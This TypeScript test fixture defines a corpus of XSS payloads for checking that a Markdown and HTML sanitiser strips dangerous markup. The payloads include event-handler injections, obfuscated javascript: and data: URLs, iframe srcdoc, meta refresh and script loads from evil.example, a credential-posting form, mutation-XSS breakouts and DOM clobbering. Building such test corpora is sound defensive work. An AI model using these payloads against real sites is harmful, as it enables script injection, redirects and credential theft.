/**
 * Raw HTML and links an answer, a document or a spec could carry (WEB-10 step 6). Each payload calls
 * `__xssHit()` if any part of it runs (a call, not `window.__xss=1`: CommonMark reads an unquoted
 * attribute value that holds `=` as text, not HTML), and names what must not be in the rendered DOM:
 *
 * - `<tag>`: no element with that name;
 * - `@attribute`: no attribute with that name, on any element;
 * - `url:scheme`: no URL attribute (`href`, `src`, `action`, …) whose value, cleaned up the way the
 *   URL parser does (controls, spaces, tabs and newlines dropped), starts with that scheme;
 * - `text:…`: that text nowhere in the rendered HTML;
 * - `style:…`: no `style` attribute that holds that text.
 *
 * `keeps` lists text that must still be shown (elements removed keeping their text, KaTeX source).
 * Every payload is also checked for the generic rules: no `on*` attribute, no script URL, no
 * element of the deny list, no `style` attribute outside KaTeX's output, no raw `id` or `name`.
 */
export interface XssPayload {
  id: string
  markdown: string
  removes: string[]
  keeps?: string[]
  /**
   * `later`: the danger would come from a step after the policy (KaTeX, the Mermaid block), so it
   * is not in the tree `rehypeRaw` makes and is checked on the rendered output only.
   */
  stage?: 'later'
  /**
   * The parser already reads it as harmless text or an attribute value; kept so that no later step
   * (serialising, re-parsing) turns it back into markup (mutation XSS).
   */
  inert?: true
}

export const XSS_CORPUS: XssPayload[] = [
  // Inline handlers, quoted and unquoted, in every case and with odd separators
  { id: 'img-onerror-unquoted', markdown: 'Look: <img src=x onerror=__xssHit()>', removes: ['@onerror'] },
  { id: 'img-onerror-bare', markdown: '<img src=x onerror>', removes: ['@onerror'] },
  { id: 'img-onerror-double-quoted', markdown: '<img src="x" onerror="__xssHit()">', removes: ['@onerror'] },
  { id: 'img-onerror-single-quoted', markdown: "<img src='x' onerror='__xssHit()'>", removes: ['@onerror'] },
  { id: 'img-upper-case', markdown: '<IMG SRC=x ONERROR=__xssHit()>', removes: ['@onerror'] },
  { id: 'img-in-paragraph', markdown: 'Before <img src=x onerror=__xssHit()> after', removes: ['@onerror'], keeps: ['Before', 'after'] },
  { id: 'div-onmouseover', markdown: '<div onmouseover="__xssHit()">hover me</div>', removes: ['@onmouseover'], keeps: ['hover me'] },
  { id: 'details-ontoggle', markdown: '<details open ontoggle=__xssHit()><summary>More</summary>text</details>', removes: ['@ontoggle'], keeps: ['More'] },
  { id: 'input-autofocus-onfocus', markdown: '<input autofocus onfocus=__xssHit()>', removes: ['@onfocus', '@autofocus'] },
  { id: 'unknown-tag-onclick', markdown: '<x onclick=__xssHit()>unknown tag</x>', removes: ['<x>', '@onclick'], keeps: ['unknown tag'] },
  { id: 'marquee-onstart', markdown: '<marquee onstart=__xssHit()>moving</marquee>', removes: ['<marquee>', '@onstart'], keeps: ['moving'] },
  { id: 'media-onerror', markdown: '<video controls><source src=x onerror=__xssHit()></video>\n\n<audio src=x onerror=__xssHit()></audio>', removes: ['<video>', '<audio>', '@onerror'] },

  // SVG and raw MathML (KaTeX's own MathML comes later and is kept)
  { id: 'svg-onload', markdown: '<svg onload=__xssHit()><circle r="5"/></svg>', removes: ['<svg>', '@onload'] },
  { id: 'svg-animate-onbegin', markdown: '<svg><animate onbegin=__xssHit() attributeName=x dur=1s></animate></svg>', removes: ['<svg>', '<animate>', '@onbegin'] },
  { id: 'svg-xlink-href', markdown: '<svg><a xlink:href="javascript:__xssHit()"><text x="0" y="10">x</text></a></svg>', removes: ['<svg>', 'url:javascript:'] },
  { id: 'svg-use-data', markdown: '<svg><use href="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=#x"/></svg>', removes: ['<svg>', '<use>'] },
  { id: 'math-maction-href', markdown: '<math><maction actiontype="statusline" xlink:href="javascript:__xssHit()">x</maction></math>', removes: ['<math>', '<maction>', 'url:javascript:'] },

  // Frames, objects and other ways to load or run another document
  { id: 'iframe-src', markdown: '<iframe src="https://evil.example/"></iframe>', removes: ['<iframe>'] },
  { id: 'iframe-srcdoc', markdown: '<iframe srcdoc="<script>parent.__xssHit()</script>"></iframe>', removes: ['<iframe>', '@srcdoc'] },
  { id: 'object-data', markdown: '<object data="javascript:__xssHit()"></object>', removes: ['<object>'] },
  { id: 'embed-src', markdown: '<embed src="javascript:__xssHit()">', removes: ['<embed>'] },
  { id: 'portal', markdown: '<portal src="https://evil.example/"></portal>', removes: ['<portal>'] },
  { id: 'iframe-in-table', markdown: '| a |\n| --- |\n| <iframe srcdoc="x"></iframe> |', removes: ['<iframe>', '@srcdoc'] },

  // The page itself: refresh, base URL, styles, scripts
  { id: 'meta-refresh', markdown: '<meta http-equiv="refresh" content="0;url=https://evil.example/">', removes: ['<meta>', 'text:evil.example'] },
  { id: 'base-href', markdown: '<base href="https://evil.example/">', removes: ['<base>'] },
  { id: 'style-hides-app', markdown: '<style>body { display: none }</style>Hello', removes: ['<style>', 'text:display: none'], keeps: ['Hello'] },
  { id: 'link-stylesheet', markdown: '<link rel="stylesheet" href="https://evil.example/x.css">', removes: ['<link>'] },
  { id: 'script-inline', markdown: '<script>__xssHit()</script>', removes: ['<script>', 'text:window.__xss'] },
  { id: 'script-src', markdown: '<script src="https://evil.example/x.js"></script>', removes: ['<script>'] },
  { id: 'style-attribute-overlay', markdown: '<p style="position:fixed;inset:0;background:red">covered</p>', removes: ['@style'], keeps: ['covered'] },
  { id: 'template-content', markdown: '<template><img src=x onerror=__xssHit()></template>', removes: ['<template>'] },
  { id: 'noscript-mxss', markdown: '<noscript><p title="</noscript><img src=x onerror=__xssHit()>"></noscript>', removes: ['<img>', '@onerror'], inert: true },
  { id: 'dialog-open', markdown: '<dialog open>Sign in again</dialog>', removes: ['<dialog>'] },

  // Forms: removed, their text kept
  { id: 'form-action', markdown: '<form action="https://evil.example/steal" method="post"><label>Key</label><input name="key"><button>Send</button></form>', removes: ['<form>', '<button>', '<label>', '@action', '@name'], keeps: ['Key', 'Send'] },
  { id: 'button-formaction', markdown: '<button formaction="javascript:__xssHit()">Go</button>', removes: ['<button>', '@formaction'], keeps: ['Go'] },
  { id: 'textarea-select', markdown: '<textarea>typed</textarea><select><option>one</option></select>', removes: ['<textarea>', '<select>', '<option>'] },

  // javascript: and other script URLs, in every case and encoding, raw and in Markdown
  { id: 'md-link-javascript', markdown: '[click](javascript:__xssHit())', removes: ['url:javascript:'], keeps: ['click'] },
  { id: 'raw-a-javascript', markdown: '<a href="javascript:__xssHit()">click</a>', removes: ['url:javascript:'], keeps: ['click'] },
  { id: 'raw-a-mixed-case', markdown: '<a href="JaVaScRiPt:__xssHit()">click</a>', removes: ['url:javascript:'] },
  { id: 'raw-a-decimal-entity', markdown: '<a href="&#106;avascript:__xssHit()">click</a>', removes: ['url:javascript:'] },
  { id: 'raw-a-hex-entity-no-semicolon', markdown: '<a href="&#x6A&#x61vascript:__xssHit()">click</a>', removes: ['url:javascript:'] },
  { id: 'raw-a-tab-inside', markdown: '<a href="java&#9;script:__xssHit()">click</a>', removes: ['url:javascript:'] },
  { id: 'raw-a-newline-inside', markdown: '<a href="java&#10;script:__xssHit()">click</a>', removes: ['url:javascript:'] },
  { id: 'raw-a-leading-controls', markdown: '<a href=" &#14; javascript:__xssHit()">click</a>', removes: ['url:javascript:'] },
  { id: 'raw-a-colon-entity', markdown: '<a href="javascript&colon;__xssHit()">click</a>', removes: ['url:javascript:'] },
  { id: 'md-link-entity', markdown: '[click](&#106;avascript:__xssHit())', removes: ['url:javascript:'] },
  { id: 'md-autolink-javascript', markdown: '<javascript:__xssHit()>', removes: ['url:javascript:'] },
  { id: 'md-reference-javascript', markdown: '[click][1]\n\n[1]: javascript:__xssHit()', removes: ['url:javascript:'] },
  { id: 'md-image-javascript', markdown: '![x](javascript:__xssHit())', removes: ['url:javascript:'] },
  { id: 'raw-a-vbscript', markdown: '<a href="vbscript:msgbox(1)">click</a>', removes: ['url:vbscript:'] },
  { id: 'md-link-data-html', markdown: '[click](data:text/html;base64,PHNjcmlwdD5wYXJlbnQuX194c3M9MTwvc2NyaXB0Pg==)', removes: ['url:data:text/html'] },
  { id: 'raw-a-data-html', markdown: '<a href="data:text/html,<script>parent.__xssHit()</script>">click</a>', removes: ['url:data:text/html'] },

  // DOM clobbering: raw ids and names
  { id: 'clobber-id-and-name', markdown: '<a id="location" href="#x">x</a><img name="cookie" src="x.png"><div id="__proto__">p</div>', removes: ['@id', '@name'] },
  { id: 'raw-heading-id', markdown: '<h2 id="config">Settings</h2>', removes: ['@id'], keeps: ['Settings'] },

  // Diagrams and formulas with HTML in them
  { id: 'mermaid-label-html', markdown: '```mermaid\ngraph TD\n  A["<img src=x onerror=__xssHit()>"] --> B\n```', removes: ['@onerror', '<foreignobject>', '<img>'], stage: 'later' },
  { id: 'katex-html-inside', markdown: '$$<img src=x onerror=__xssHit()>$$', removes: ['@onerror', '<img>'], stage: 'later' },
  { id: 'katex-href-javascript', markdown: '$$\\href{javascript:__xssHit()}{click}$$', removes: ['url:javascript:', '<a>'], stage: 'later' },
  { id: 'katex-html-commands', markdown: '$$\\htmlId{location}{x} \\htmlStyle{position:fixed}{y}$$', removes: ['@id', 'style:position:fixed'], stage: 'later' },

  // Nested and malformed tags (safe-components.test.ts)
  { id: 'invalid-tag-name', markdown: 'a <sq+qr>b</sq+qr> <img src=x onerror=__xssHit()> c', removes: ['@onerror'], keeps: ['<sq+qr>b</sq+qr>'] },
  { id: 'misnested-tags', markdown: '<div><p><b>x</div></p></b><img src=x onerror=__xssHit()>', removes: ['@onerror'], keeps: ['x'] },
  { id: 'comment-breakout', markdown: '<!-- --><img src=x onerror=__xssHit()> -->', removes: ['@onerror'] },
  { id: 'nested-quotes-title', markdown: '<p title="</p><img src=x onerror=__xssHit()>">t</p>', removes: ['<img>', '@onerror'], inert: true },
]
